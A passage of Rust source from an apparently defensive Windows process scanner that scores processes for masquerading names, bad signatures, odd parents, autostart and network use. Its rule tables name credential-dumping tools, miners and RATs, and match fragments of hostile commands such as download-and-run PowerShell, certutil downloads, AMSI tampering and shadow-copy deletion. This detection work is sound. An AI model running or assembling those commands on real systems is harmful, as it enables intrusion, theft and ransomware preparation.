//! Process heuristics (guide §2–3, §8, §15, §36): per-image path policies, Unicode / digit /
//! edit-distance look-alikes as separate signals, renamed system utilities, fake Microsoft
//! metadata, parent policies with PID-reuse checks, single-instance groups judged as a whole,
//! suspicious launch chains and command lines, autostart + network correlation, known tool
//! categories, catalog hints and exact hash indicators. Missing data becomes a limitation, never a
//! silent "clean".

use std::collections::HashMap;

use super::model::{Category, Family, Finding, Signal, Subject};
use super::procinfo2::VersionInfo;
use super::sig::SigInfo;
use super::util::{self, dirs, file_name, parent_dir, under};
use crate::win32::sys::Proc;

/// Facts about one image file, gathered by the engine (cached).
#[derive(Clone, Debug)]
pub struct PathFacts {
    pub sig: SigInfo,
    pub ver: VersionInfo,
    pub exists: bool,
    pub sha256: Option<String>,
}

#[derive(Clone, Debug, Default)]
pub struct NetFacts {
    pub external: Vec<String>,
    pub established: usize,
    pub listening: Vec<String>,
}

pub struct Ctx<'a> {
    pub facts: &'a HashMap<String, PathFacts>,
    pub cmdlines: &'a HashMap<(u32, i64), String>,
    /// Lowercase target path -> autostart entries that start it.
    pub persist: &'a HashMap<String, Vec<String>>,
    pub net: &'a HashMap<u32, NetFacts>,
    pub extra: &'a HashMap<(u32, i64), Vec<Signal>>,
    pub iocs: &'a HashMap<String, String>,
}

#[derive(Clone, Copy, PartialEq, Eq)]
enum Single {
    No,
    Global,
    PerSession,
}

const S32: u8 = 1;
const WOW: u8 = 2;
const WIN: u8 = 4;
const WBEM: u8 = 8;
const PS: u8 = 16;

/// Windows images, where they may run from, their expected parents, and whether only one runs.
const SYSTEM: [(&str, u8, &[&str], Single); 35] = [
    ("svchost.exe", S32 | WOW, &["services.exe"], Single::No),
    ("lsass.exe", S32, &["wininit.exe"], Single::Global),
    ("lsaiso.exe", S32, &["wininit.exe"], Single::Global),
    ("services.exe", S32, &["wininit.exe"], Single::Global),
    ("wininit.exe", S32, &["smss.exe"], Single::Global),
    ("csrss.exe", S32, &["smss.exe"], Single::PerSession),
    ("smss.exe", S32, &["system", "smss.exe"], Single::No),
    ("winlogon.exe", S32, &["smss.exe"], Single::PerSession),
    ("taskhostw.exe", S32, &["svchost.exe"], Single::No),
    ("dwm.exe", S32, &["winlogon.exe"], Single::PerSession),
    ("spoolsv.exe", S32, &["services.exe"], Single::Global),
    ("searchindexer.exe", S32, &["services.exe"], Single::Global),
    ("runtimebroker.exe", S32, &["svchost.exe"], Single::No),
    ("sihost.exe", S32, &["svchost.exe"], Single::No),
    ("fontdrvhost.exe", S32, &[], Single::No),
    ("conhost.exe", S32, &[], Single::No),
    ("rundll32.exe", S32 | WOW, &[], Single::No),
    ("dllhost.exe", S32 | WOW, &[], Single::No),
    ("regsvr32.exe", S32 | WOW, &[], Single::No),
    ("cmd.exe", S32 | WOW, &[], Single::No),
    ("mshta.exe", S32 | WOW, &[], Single::No),
    ("wscript.exe", S32 | WOW, &[], Single::No),
    ("cscript.exe", S32 | WOW, &[], Single::No),
    ("ctfmon.exe", S32 | WOW, &[], Single::No),
    ("audiodg.exe", S32, &[], Single::No),
    ("wmiprvse.exe", WBEM, &[], Single::No),
    ("userinit.exe", S32 | WOW, &[], Single::No),
    ("taskmgr.exe", S32 | WOW, &[], Single::No),
    ("smartscreen.exe", S32, &[], Single::No),
    ("msiexec.exe", S32 | WOW, &[], Single::No),
    ("certutil.exe", S32 | WOW, &[], Single::No),
    ("bitsadmin.exe", S32 | WOW, &[], Single::No),
    ("schtasks.exe", S32 | WOW, &[], Single::No),
    ("powershell.exe", PS, &[], Single::No),
    ("explorer.exe", WIN | WOW, &[], Single::No),
];

/// Names malware imitates (stems), for look-alike checks.
const PROTECTED: [&str; 28] = [
    "svchost", "lsass", "csrss", "smss", "wininit", "winlogon", "services", "explorer", "taskhostw", "spoolsv", "conhost", "rundll32", "dllhost", "runtimebroker", "sihost",
    "ctfmon", "searchindexer", "audiodg", "wmiprvse", "userinit", "taskmgr", "msmpeng", "powershell", "lsaiso", "fontdrvhost", "dwm", "smartscreen", "regsvr32",
];

/// Real programs one edit away from a protected name.
const NEAR_EXEMPT: [&str; 12] = ["service", "explore", "iexplore", "dashost", "conhost", "svchost", "wslhost", "sihost", "dllhost", "smsvchost", "aihost", "wihost"];

const MINERS: [&str; 18] = [
    "xmrig", "xmrig-cuda", "xmrig-amd", "xmr-stak", "xmr-stak-cpu", "minerd", "cpuminer", "cgminer", "bfgminer", "ethminer", "nheqminer", "phoenixminer", "nbminer", "lolminer",
    "nanominer", "srbminer", "teamredminer", "t-rex",
];
const CRED_TOOLS: [&str; 8] = ["mimikatz", "wce", "pwdump", "pwdump7", "lazagne", "gsecdump", "fgdump", "mimidrv"];
const MALWARE_NAMES: [&str; 10] = ["njrat", "msdcsc", "windows update", "windowsupdate", "svchost32", "darkcomet", "nanocore", "remcos", "asyncclient", "quasar client"];

const DOC_HOSTS: [&str; 13] = ["winword", "excel", "powerpnt", "outlook", "onenote", "msaccess", "mspub", "acrord32", "acrobat", "foxitpdfreader", "wordpad", "hwp", "visio"];
const BROWSERS: [&str; 7] = ["chrome", "msedge", "firefox", "opera", "brave", "iexplore", "vivaldi"];
const SCRIPT_CHILD: [&str; 14] = ["powershell", "pwsh", "cmd", "wscript", "cscript", "mshta", "rundll32", "regsvr32", "certutil", "bitsadmin", "msbuild", "installutil", "schtasks", "wmic"];

const DOC_EXTS: [&str; 18] = ["pdf", "doc", "docx", "xls", "xlsx", "ppt", "pptx", "jpg", "jpeg", "png", "gif", "txt", "rtf", "mp3", "mp4", "zip", "rar", "csv"];

fn stem(name: &str) -> String {
    let n = name.to_lowercase();
    n.strip_suffix(".exe").unwrap_or(&n).to_string()
}

fn allowed(name: &str, path_dir: &str, mask: u8) -> bool {
    let d = dirs();
    (mask & S32 != 0 && path_dir == d.system32)
        || (mask & WOW != 0 && path_dir == d.syswow64)
        || (mask & WIN != 0 && path_dir == d.windows)
        || (mask & WBEM != 0 && (path_dir == format!(r"{}\wbem", d.system32) || path_dir == format!(r"{}\wbem", d.syswow64)))
        || (mask & PS != 0 && (path_dir == format!(r"{}\windowspowershell\v1.0", d.system32) || path_dir == format!(r"{}\windowspowershell\v1.0", d.syswow64)))
        || (name == "explorer.exe" && path_dir == d.windows)
}

/// Optimal string alignment distance (a transposition counts as one edit), on characters.
pub fn distance(a: &str, b: &str) -> usize {
    let a: Vec<char> = a.chars().collect();
    let b: Vec<char> = b.chars().collect();
    let (n, m) = (a.len(), b.len());
    let mut d = vec![vec![0usize; m + 1]; n + 1];
    for (i, row) in d.iter_mut().enumerate() {
        row[0] = i;
    }
    for j in 0..=m {
        d[0][j] = j;
    }
    for i in 1..=n {
        for j in 1..=m {
            let cost = usize::from(a[i - 1] != b[j - 1]);
            d[i][j] = (d[i - 1][j] + 1).min(d[i][j - 1] + 1).min(d[i - 1][j - 1] + cost);
            if i > 1 && j > 1 && a[i - 1] == b[j - 2] && a[i - 2] == b[j - 1] {
                d[i][j] = d[i][j].min(d[i - 2][j - 2] + 1);
            }
        }
    }
    d[n][m]
}

/// Unicode confusables → Latin (Cyrillic, Greek, fullwidth, Latin look-alikes). Only non-ASCII
/// characters are folded here; digit swaps are a separate signal.
pub fn confusable_skeleton(s: &str) -> (String, bool) {
    let mut changed = false;
    let out = s
        .chars()
        .map(|c| {
            let m = match c {
                'а' | 'α' | 'ɑ' | 'Ꭺ' => 'a',
                'в' | 'ʙ' | 'β' => 'b',
                'с' | 'ϲ' | 'ⅽ' => 'c',
                'ԁ' | 'ⅾ' => 'd',
                'е' | 'ε' | 'ҽ' | 'ℯ' => 'e',
                'ғ' => 'f',
                'ɡ' | 'ց' => 'g',
                'һ' | 'н' => 'h',
                'і' | 'ı' | 'ι' | 'ӏ' | 'ⅰ' | 'ɩ' => 'i',
                'ј' | 'ϳ' => 'j',
                'к' | 'κ' => 'k',
                'ⅼ' | 'ǀ' => 'l',
                'м' | 'ⅿ' => 'm',
                'ո' | 'п' => 'n',
                'о' | 'ο' | 'օ' | 'σ' => 'o',
                'р' | 'ρ' => 'p',
                'ԛ' => 'q',
                'г' => 'r',
                'ѕ' | 'ꜱ' => 's',
                'т' | 'τ' => 't',
                'υ' | 'ս' => 'u',
                'ν' | 'ѵ' | 'ⅴ' => 'v',
                'ԝ' | 'ѡ' => 'w',
                'х' | 'χ' | 'ⅹ' => 'x',
                'у' | 'γ' | 'ү' => 'y',
                'ᴢ' => 'z',
                c if ('\u{FF01}'..='\u{FF5E}').contains(&c) => char::from_u32(c as u32 - 0xFEE0).unwrap_or(c).to_ascii_lowercase(),
                other => other,
            };
            if m != c {
                changed = true;
            }
            m
        })
        .collect();
    (out, changed)
}

fn digit_fold(s: &str) -> Vec<String> {
    if !s.chars().any(|c| c.is_ascii_digit()) {
        return Vec::new();
    }
    let base: String = s.chars().map(|c| match c {
        '0' => 'o',
        '3' => 'e',
        '4' => 'a',
        '5' => 's',
        '7' => 't',
        '8' => 'b',
        other => other,
    }).collect();
    vec![base.replace('1', "l"), base.replace('1', "i")]
}

const BIDI: [char; 9] = ['\u{202A}', '\u{202B}', '\u{202C}', '\u{202D}', '\u{202E}', '\u{2066}', '\u{2067}', '\u{2068}', '\u{2069}'];

/// Name-only signals (also used for files and autostart entries).
pub fn name_signals(name: &str, path_lower: &str, sig: Option<&SigInfo>) -> Vec<Signal> {
    let mut out = Vec::new();
    if name.is_empty() {
        return out;
    }
    let lower = name.to_lowercase();
    if lower.chars().any(|c| BIDI.contains(&c) || c == '\u{200E}' || c == '\u{200F}') {
        out.push(Signal::new("NAME_BIDI_CONTROL", Family::Identity, 40, "The name hides its real extension with a right-to-left control character", format!("Raw name: {:?}", name)).t("T1036.002"));
    }
    let s = stem(name);
    let exact_system = SYSTEM.iter().any(|(n, ..)| *n == lower);
    if !exact_system && !PROTECTED.contains(&s.as_str()) {
        let (skel, confusable) = confusable_skeleton(&s);
        if confusable {
            if let Some(t) = PROTECTED.iter().find(|t| skel == **t) {
                out.push(Signal::new("NAME_UNICODE_CONFUSABLE", Family::Identity, 40, format!("Unicode look-alike of the Windows name {t}.exe"), format!("Name {name:?} reads as {skel}.exe")).t("T1036"));
            }
        }
        let folded = digit_fold(&skel);
        if let Some(t) = PROTECTED.iter().find(|t| folded.iter().any(|f| f == **t)) {
            out.push(Signal::new("NAME_DIGIT_SUBSTITUTION", Family::Identity, 30, format!("Digits replace letters to imitate {t}.exe"), format!("{name} → {t}.exe")).t("T1036"));
        } else if !NEAR_EXEMPT.contains(&skel.as_str()) && skel.chars().count() >= 4 && !sig.is_some_and(|s| s.microsoft()) {
            let trusted = sig.is_some_and(|s| s.verified()) && !util::user_writable(path_lower);
            for t in PROTECTED {
                let tl = t.chars().count();
                if tl < 5 {
                    continue;
                }
                let d = distance(&skel, t);
                let max = if tl >= 9 { 2 } else { 1 };
                if d >= 1 && d <= max {
                    let w = if trusted { 8 } else { 20 };
                    out.push(Signal::new("NAME_EDIT_DISTANCE", Family::Identity, w, format!("Name is {d} edit{} away from the Windows name {t}.exe", if d > 1 { "s" } else { "" }), format!("{name} vs {t}.exe")).t("T1036.005"));
                    break;
                }
            }
        }
    }
    // Double extension / disguised type.
    let parts: Vec<&str> = lower.rsplitn(3, '.').collect();
    if parts.len() == 3 && matches!(parts[0], "exe" | "scr" | "com" | "pif" | "bat" | "cmd" | "js" | "vbs" | "hta" | "lnk") && DOC_EXTS.contains(&parts[1].trim()) {
        out.push(Signal::new("NAME_DOUBLE_EXTENSION", Family::Identity, 25, "Double extension disguises an executable as a document", name.to_string()).t("T1036.007"));
    } else if lower.contains("  .") || lower.contains(" .exe") {
        out.push(Signal::new("NAME_SPACE_BEFORE_EXTENSION", Family::Identity, 20, "Spaces before the extension hide the real file type", name.to_string()).t("T1036.006"));
    }
    if ((lower.ends_with(".scr") || lower.ends_with(".pif")) || (lower.ends_with(".com") && !util::in_windows(path_lower))) && !sig.is_some_and(|s| s.microsoft()) {
        out.push(Signal::new("NAME_RISKY_EXTENSION", Family::Identity, 15, "Screen saver / PIF / COM executable type", name.to_string()).t("T1036.008"));
    }
    // Known tool / malware names (no Windows-folder exemption, guide §3.9).
    if MINERS.contains(&s.as_str()) {
        out.push(Signal::new("REP_MINER_NAME", Family::Reputation, 30, "Name of a cryptocurrency miner", name.to_string()).t("T1496").cat(Category::PotentiallyUnwanted));
    } else if CRED_TOOLS.contains(&s.as_str()) {
        out.push(Signal::new("REP_CREDENTIAL_TOOL_NAME", Family::Reputation, 35, "Name of a credential dumping tool", name.to_string()).t("T1003").cat(Category::DualUseTool));
    } else if MALWARE_NAMES.contains(&s.as_str()) {
        out.push(Signal::new("REP_MALWARE_NAME", Family::Reputation, 40, "Name used by known malware", name.to_string()));
    } else if let Some((e, tool)) = super::catalog::name_hint(&s) {
        if !sig.is_some_and(|s| s.microsoft()) {
            let w = if tool { 5 } else if sig.is_some_and(|s| s.verified()) { 8 } else { 15 };
            let mut sgn = Signal::new(
                "REP_CATALOG_NAME",
                Family::Reputation,
                w,
                format!("Name matches the catalog {} entry {} ({})", if e.source == super::catalog::Source::Mitre { "MITRE ATT&CK" } else { "Malpedia" }, e.name, e.id),
                format!("A name alone is not proof: {}", e.url()),
            );
            if tool {
                sgn = sgn.cat(Category::DualUseTool);
            }
            out.push(sgn);
        }
    }
    out
}

/// Normalizes a command line for heuristic checks: strips `cmd.exe` caret escapes (`^`) and
/// PowerShell backtick escapes (`` ` ``), collapses whitespace to single spaces, and lowercases.
pub fn normalize_cmd(cmd: &str) -> String {
    let stripped: String = cmd.chars().filter(|&c| c != '^' && c != '`').collect();
    let mut out = String::with_capacity(stripped.len());
    let mut prev_space = false;
    for ch in stripped.chars() {
        if ch.is_whitespace() {
            if !prev_space && !out.is_empty() {
                out.push(' ');
                prev_space = true;
            }
        } else {
            for lc in ch.to_lowercase() {
                out.push(lc);
            }
            prev_space = false;
        }
    }
    out
}

fn looks_base64(tok: &str) -> bool {
    let t = tok.trim_matches(['"', '\'']);
    t.len() >= 20 && t.bytes().all(|b| b.is_ascii_alphanumeric() || matches!(b, b'+' | b'/' | b'='))
}

fn has_ps_encoded_flag(tokens: &[&str]) -> bool {
    for (i, &tok) in tokens.iter().enumerate() {
        let Some(flag) = tok.strip_prefix('-').or_else(|| tok.strip_prefix('/')) else { continue };
        let flag = flag.split('=').next().unwrap_or(flag);
        if matches!(flag, "ec" | "en" | "enc" | "enco" | "encod" | "encode" | "encoded" | "encodedc" | "encodedco" | "encodedcom" | "encodedcomm" | "encodedcomma" | "encodedcomman" | "encodedcommand") {
            return true;
        }
        if flag == "e" && tokens.get(i + 1).is_some_and(|next| looks_base64(next)) {
            return true;
        }
    }
    false
}

fn has_ps_hidden_flag(tokens: &[&str]) -> bool {
    for (i, &tok) in tokens.iter().enumerate() {
        let Some(flag) = tok.strip_prefix('-').or_else(|| tok.strip_prefix('/')) else { continue };
        if let Some((k, v)) = flag.split_once('=') {
            if "windowstyle".starts_with(k) && !k.is_empty() && matches!(v, "h" | "hid" | "hidden" | "1") {
                return true;
            }
        } else if "windowstyle".starts_with(flag) && !flag.is_empty() {
            if tokens.get(i + 1).is_some_and(|v| matches!(v.trim_matches(['"', '\'']), "h" | "hid" | "hidden" | "1")) {
                return true;
            }
        }
    }
    false
}

fn lolbin_args(name: &str, cmd: &str) -> Option<(&'static str, &'static str, u32, String)> {
    let c = normalize_cmd(cmd);
    let tokens: Vec<&str> = c.split_whitespace().collect();
    let short = |s: &str| -> String {
        let s: String = s.chars().take(300).collect();
        util::redact(&s)
    };
    match name {
        "powershell.exe" | "pwsh.exe" => {
            if c.contains("win32_shadowcopy") && c.contains("delete") {
                return Some(("LOLBIN_BACKUP_DELETE", "PowerShell deletes Volume Shadow Copies", 45, short(cmd)));
            }
            if c.contains("add-mppreference") || (c.contains("set-mppreference") && (c.contains("disablerealtimemonitoring") || c.contains("disableioavprotection"))) || c.contains("amsiutils") || c.contains("amsiinitfailed") {
                return Some(("LOLBIN_POWERSHELL_TAMPER", "PowerShell tampers with Microsoft Defender / AMSI", 40, short(cmd)));
            }
            let enc = has_ps_encoded_flag(&tokens);
            let dl = ["downloadstring", "downloadfile", "invoke-webrequest", "iwr ", "net.webclient", "start-bitstransfer", "invoke-restmethod", "irm "].iter().any(|k| c.contains(k));
            let exec = c.contains("iex") || c.contains("invoke-expression") || c.contains("frombase64string") || c.contains("[reflection.assembly]::load");
            let hidden = has_ps_hidden_flag(&tokens);
            if enc || (dl && exec) || (hidden && (dl || exec)) {
                return Some(("LOLBIN_POWERSHELL_ARGS", "PowerShell with encoded / download-and-run arguments", 35, short(cmd)));
            }
        }
        "mshta.exe" if c.contains("http:") || c.contains("https:") || c.contains("javascript:") || c.contains("vbscript:") => {
            return Some(("LOLBIN_MSHTA_REMOTE", "mshta runs remote or inline script", 35, short(cmd)));
        }
        "rundll32.exe" if c.contains("javascript:") || c.contains("url.dll") && c.contains("http") || c.contains(r"\appdata\") || c.contains(r"\temp\") || c.contains(r"\users\public\") => {
            return Some(("LOLBIN_RUNDLL32", "rundll32 loads code from a user-writable folder or script", 30, short(cmd)));
        }
        "regsvr32.exe" if c.contains("/i:http") || c.contains("scrobj.dll") || c.contains(r"\appdata\") || c.contains(r"\temp\") => {
            return Some(("LOLBIN_REGSVR32", "regsvr32 registers a remote script or a DLL from a user-writable folder", 35, short(cmd)));
        }
        "certutil.exe" if c.contains("-urlcache") || c.contains("/urlcache") || c.contains("-decode") || c.contains("/decode") || (c.contains("-verifyctl") || c.contains("/verifyctl")) && c.contains("http") => {
            return Some(("LOLBIN_CERTUTIL", "certutil downloads or decodes a file", 35, short(cmd)));
        }
        "bitsadmin.exe" if c.contains("/transfer") || c.contains("/addfile") => {
            return Some(("LOLBIN_BITSADMIN", "bitsadmin transfers a file", 25, short(cmd)));
        }
        "wmic.exe" if c.contains("shadowcopy") && c.contains("delete") => {
            return Some(("LOLBIN_BACKUP_DELETE", "wmic deletes Volume Shadow Copies (ransomware preparation)", 45, short(cmd)));
        }
        "wmic.exe" if c.contains("process call create") || c.contains("/format:") && c.contains("http") => {
            return Some(("LOLBIN_WMIC", "wmic starts a process or runs a remote XSL", 30, short(cmd)));
        }
        "schtasks.exe" if c.contains("/create") && (c.contains(r"\appdata\") || c.contains(r"\temp\") || c.contains(r"\users\public\") || c.contains("powershell") || c.contains("mshta")) => {
            return Some(("LOLBIN_SCHTASKS", "schtasks creates a task that runs from a user-writable folder or script host", 30, short(cmd)));
        }
        "msiexec.exe" if c.contains("http://") || c.contains("https://") => {
            return Some(("LOLBIN_MSIEXEC_REMOTE", "msiexec installs a remote package over HTTP(S)", 35, short(cmd)));
        }
        "hh.exe" if c.contains("http://") || c.contains("https://") => {
            return Some(("LOLBIN_HH_REMOTE", "HTML Help opens a remote URL", 30, short(cmd)));
        }
        "forfiles.exe" if (c.contains(" /c ") || c.contains(" -c ")) && ["powershell", "mshta", "rundll32", "regsvr32", "certutil", "wscript", "cscript"].iter().any(|k| c.contains(k)) => {
            return Some(("LOLBIN_FORFILES", "forfiles proxies execution of a script or LOLBin", 30, short(cmd)));
        }
        "curl.exe" if (c.contains(" -o ") || c.contains(" --output ")) && (c.contains(r"\temp\") || c.contains(r"\appdata\") || c.contains(r"\users\public\")) && [".exe", ".dll", ".ps1", ".bat", ".vbs", ".hta", ".msi", ".scr"].iter().any(|e| c.contains(e)) => {
            return Some(("LOLBIN_CURL_DROP", "curl downloads an executable or script into a user-writable folder", 25, short(cmd)));
        }
        "cmd.exe" if (c.contains("powershell") && (c.contains("-enc") || c.contains("downloadstring") || c.contains("frombase64string"))) || c.contains("vssadmin delete shadows") || c.contains("bcdedit") && (c.contains("recoveryenabled no") || c.contains("ignoreallfailures")) => {
            return Some(("LOLBIN_CMD_CHAIN", "cmd chains PowerShell download / shadow copy deletion", 35, short(cmd)));
        }
        "bcdedit.exe" if (c.contains("recoveryenabled") && c.contains("no")) || (c.contains("bootstatuspolicy") && c.contains("ignoreallfailures")) => {
            return Some(("LOLBIN_BACKUP_DELETE", "bcdedit disables Windows recovery (ransomware preparation)", 45, short(cmd)));
        }
        "vssadmin.exe" | "wbadmin.exe" if c.contains("delete") && (c.contains("shadows") || c.contains("catalog")) => {
            return Some(("LOLBIN_BACKUP_DELETE", "Deletes shadow copies / backup catalog (ransomware preparation)", 45, short(cmd)));
        }
        "wscript.exe" | "cscript.exe" => {
            let user = c.contains(r"\appdata\") || c.contains(r"\temp\") || c.contains(r"\downloads\") || c.contains(r"\users\public\");
            if user && (c.contains(".js") || c.contains(".vbs") || c.contains(".jse") || c.contains(".vbe") || c.contains(".wsf")) {
                return Some(("LOLBIN_SCRIPT_USER_WRITABLE", "Script host runs a script from a user-writable folder", 25, short(cmd)));
            }
        }
        _ => {}
    }
    None
}

/// Assesses all processes; returns findings for those with at least one signal or limitation of
/// note (limitations alone are kept so the UI can say "not fully checked").
pub fn assess(procs: &[Proc], ctx: &Ctx) -> (HashMap<(u32, i64), Finding>, usize) {
    let by_pid: HashMap<u32, &Proc> = procs.iter().map(|p| (p.pid, p)).collect();
    let mut out = HashMap::new();
    let mut partial = 0usize;
    let mut groups: HashMap<(&'static str, u32), Vec<&Proc>> = HashMap::new();
    let windir = &dirs().windows;
    for p in procs {
        if p.pid <= 4 {
            continue; // System Idle Process and System: kernel pseudo-processes, not image files
        }
        let key = (p.pid, p.create);
        let name = p.name.clone();
        let lower_name = name.to_lowercase();
        let path = p.info.path.clone();
        let pl = path.to_lowercase();
        let dir = parent_dir(&pl).to_string();
        let facts = ctx.facts.get(&pl);
        let mut sig_opt = facts.map(|f| &f.sig);
        let mut signals: Vec<Signal> = Vec::new();
        let mut limits: Vec<String> = Vec::new();
        if path.is_empty() {
            limits.push("Image path unavailable (protected process or access denied): path and signature rules not applied".into());
            partial += 1;
        } else if facts.is_none() {
            limits.push("File facts not collected yet".into());
        }
        if let Some(f) = facts {
            if matches!(f.sig.status, super::sig::SigStatus::NotChecked | super::sig::SigStatus::Error(_)) {
                limits.push(format!("Signature: {}", f.sig.describe()));
                sig_opt = None;
            }
        }
        let sig_bad = sig_opt.is_some_and(|s| s.bad());
        let sig_ms = sig_opt.is_some_and(|s| s.microsoft());

        // 1. System name, wrong place / bad signature.
        if let Some((sys_name, mask, parents, single)) = SYSTEM.iter().find(|(n, ..)| *n == lower_name) {
            if !path.is_empty() {
                if !allowed(sys_name, &dir, *mask) {
                    signals.push(Signal::new("PROC_SYSTEM_NAME_WRONG_PATH", Family::Identity, 35, format!("Windows process name {sys_name} running from an unexpected folder"), util::redact(&path)).t("T1036.005"));
                }
                if sig_bad {
                    signals.push(Signal::new("PROC_SYSTEM_NAME_BAD_SIGNATURE", Family::Identity, 30, format!("{sys_name} without a valid Microsoft signature"), sig_opt.map(|s| s.describe()).unwrap_or_default()).t("T1036.001"));
                } else if sig_opt.is_some_and(|s| s.verified() && !s.microsoft()) {
                    signals.push(Signal::new("PROC_SYSTEM_NAME_FOREIGN_SIGNER", Family::Identity, 30, format!("{sys_name} signed by someone other than Microsoft"), sig_opt.map(|s| s.describe()).unwrap_or_default()).t("T1036.005"));
                }
            }
            // Parent policy (only when the parent is still the same process: PID reuse check).
            if !parents.is_empty() {
                match by_pid.get(&p.ppid) {
                    Some(parent) if parent.create <= p.create && parent.pid != p.pid => {
                        let pn = if parent.pid == 4 { "system".to_string() } else { parent.name.to_lowercase() };
                        if !parents.contains(&pn.as_str()) {
                            signals.push(Signal::new("PROC_PARENT_MISMATCH", Family::Lineage, 30, format!("{sys_name} started by {} (expected {})", parent.name, parents.join(" / ")), format!("Parent PID {}", parent.pid)).t("T1036"));
                        }
                    }
                    _ => limits.push("Parent exited or its PID was reused: lineage unknown".into()),
                }
            }
            if *single != Single::No {
                let k = if *single == Single::PerSession { p.session } else { u32::MAX };
                groups.entry((sys_name, k)).or_default().push(p);
            }
        }
        // 2. Name-only signals (look-alikes, extensions, known names, catalog).
        signals.extend(name_signals(&name, &pl, sig_opt));
        // 3. Renamed Windows utility / fake Microsoft metadata.
        if let Some(f) = facts {
            let orig = f.ver.original.to_lowercase();
            let orig = orig.trim_end_matches(".mui").to_string();
            if !orig.is_empty() && stem(&orig) != stem(&lower_name) && sig_ms {
                let known = SYSTEM.iter().any(|(n, ..)| *n == orig) || PROTECTED.contains(&stem(&orig).as_str()) || SCRIPT_CHILD.contains(&stem(&orig).as_str()) || ["ping.exe", "net.exe", "net1.exe", "reg.exe", "sc.exe", "whoami.exe", "nltest.exe", "procdump.exe", "psexec.exe", "psexesvc.exe", "wevtutil.exe", "vssadmin.exe", "bcdedit.exe", "netsh.exe"].contains(&orig.as_str());
                if known {
                    signals.push(Signal::new("PROC_RENAMED_SYSTEM_BINARY", Family::Identity, 35, format!("A renamed Windows utility: really {}", f.ver.original), format!("Running as {name}")).t("T1036.003"));
                }
            }
            if f.ver.company.to_lowercase().contains("microsoft") && sig_bad && !under(&pl, windir) {
                signals.push(Signal::new("PROC_FAKE_MICROSOFT_METADATA", Family::Identity, 30, "Says it is from Microsoft, but has no valid signature", format!("{} — {}", f.ver.company, f.sig.describe())).t("T1036.001"));
            }
            if !f.exists {
                signals.push(Signal::new("PROC_IMAGE_DELETED", Family::Identity, 20, "The program file was deleted or replaced after it started", util::redact(&path)).t("T1070.004"));
            }
            if let (Some(h), true) = (&f.sha256, !ctx.iocs.is_empty()) {
                if let Some(label) = ctx.iocs.get(h) {
                    signals.push(Signal::new("REP_HASH_IOC", Family::Reputation, 100, format!("SHA-256 matches a known malicious file: {label}"), h.clone()).cat(Category::ConfirmedMalware));
                }
            }
        }
        // 4. Location and signature context (weak).
        if !pl.is_empty() {
            if let Some(kind) = util::risky_location(&pl) {
                signals.push(Signal::new("FILE_RISKY_LOCATION", Family::Location, 10, format!("Runs from {kind}, where malware often hides"), util::redact(&path)));
            }
            if sig_bad && util::user_writable(&pl) {
                let s = sig_opt.map(|s| s.describe()).unwrap_or_default();
                signals.push(Signal::new("SIG_UNTRUSTED_USER_FOLDER", Family::Signature, 10, "Not validly signed, in a folder any user can write to", s));
                if facts.is_some_and(|f| f.ver.company.is_empty() && f.ver.description.is_empty()) {
                    signals.push(Signal::new("FILE_NO_METADATA", Family::Signature, 5, "No description, company or version information", String::new()));
                }
            } else if let Some(s) = sig_opt.filter(|s| matches!(s.status, super::sig::SigStatus::Invalid(_))) {
                signals.push(Signal::new("SIG_INVALID", Family::Signature, 20, "Invalid digital signature", s.describe()).t("T1036.001"));
            }
        }
        // 5. Launch chain.
        if let Some(parent) = by_pid.get(&p.ppid).filter(|q| q.create <= p.create && q.pid != p.pid) {
            let ps = stem(&parent.name);
            let cs = stem(&name);
            if SCRIPT_CHILD.contains(&cs.as_str()) {
                if DOC_HOSTS.contains(&ps.as_str()) {
                    signals.push(Signal::new("PROC_DOCUMENT_SPAWNS_SCRIPT", Family::Behavior, 35, format!("A document app ({}) started {}", parent.name, name), format!("Parent PID {}", parent.pid)).t("T1204.002"));
                } else if BROWSERS.contains(&ps.as_str()) && matches!(cs.as_str(), "wscript" | "cscript" | "mshta" | "powershell" | "pwsh") {
                    signals.push(Signal::new("PROC_BROWSER_SPAWNS_SCRIPT", Family::Behavior, 20, format!("A browser ({}) started {}", parent.name, name), format!("Parent PID {}", parent.pid)).t("T1204"));
                }
            }
        }
        // 6. Command line.
        if let Some(cmd) = ctx.cmdlines.get(&key) {
            if let Some((rule, title, w, ev)) = lolbin_args(&lower_name, cmd) {
                let t = match rule {
                    "LOLBIN_POWERSHELL_ARGS" => "T1059.001",
                    "LOLBIN_POWERSHELL_TAMPER" => "T1562.001",
                    "LOLBIN_MSHTA_REMOTE" => "T1218.005",
                    "LOLBIN_MSIEXEC_REMOTE" => "T1218.007",
                    "LOLBIN_HH_REMOTE" => "T1218.001",
                    "LOLBIN_FORFILES" => "T1202",
                    "LOLBIN_RUNDLL32" => "T1218.011",
                    "LOLBIN_REGSVR32" => "T1218.010",
                    "LOLBIN_CERTUTIL" | "LOLBIN_BITSADMIN" | "LOLBIN_CURL_DROP" => "T1105",
                    "LOLBIN_SCHTASKS" => "T1053.005",
                    "LOLBIN_BACKUP_DELETE" => "T1490",
                    _ => "T1059",
                };
                signals.push(Signal::new(rule, Family::Behavior, w, title, ev).t(t));
            }
        }
        // 7. Autostart of an untrusted file.
        if let Some(entries) = ctx.persist.get(&pl) {
            if util::user_writable(&pl) && !sig_opt.is_some_and(|s| s.verified()) {
                // Unsigned per-user apps that autostart are common; it weighs more from a place
                // real installers don't use, or for a file without any version information.
                let no_meta = facts.is_some_and(|f| f.ver.company.is_empty() && f.ver.description.is_empty() && f.ver.product.is_empty());
                let unusual = util::risky_location(&pl).is_some() || no_meta;
                let (w, title) = if unusual { (30, "Starts automatically from an unusual user-writable place, unsigned") } else { (10, "Starts automatically, unsigned, from a user folder") };
                signals.push(Signal::new("PERSIST_UNTRUSTED_AUTOSTART", Family::Persistence, w, title, entries.join("; ")).t("T1547.001"));
            }
        }
        // 8. Network (context only).
        if let Some(n) = ctx.net.get(&p.pid) {
            if !n.external.is_empty() && !sig_opt.is_some_and(|s| s.verified()) {
                let shown: Vec<&str> = n.external.iter().take(4).map(String::as_str).collect();
                signals.push(Signal::new("NET_EXTERNAL_CONNECTIONS", Family::Network, 10, format!("{} connection(s) to {} external address(es)", n.established, n.external.len()), shown.join(", ")).t("T1071"));
            }
            if !n.listening.is_empty() && util::user_writable(&pl) && !sig_opt.is_some_and(|s| s.verified()) {
                signals.push(Signal::new("NET_UNTRUSTED_LISTENER", Family::Network, 15, "Unsigned program from a user folder listens for incoming connections", n.listening.join(", ")).t("T1571"));
            }
        }
        if let Some(extra) = ctx.extra.get(&key) {
            signals.extend(extra.iter().cloned());
        }
        // Correlation (guide §16.6): a disguised name, no valid signature and live Internet
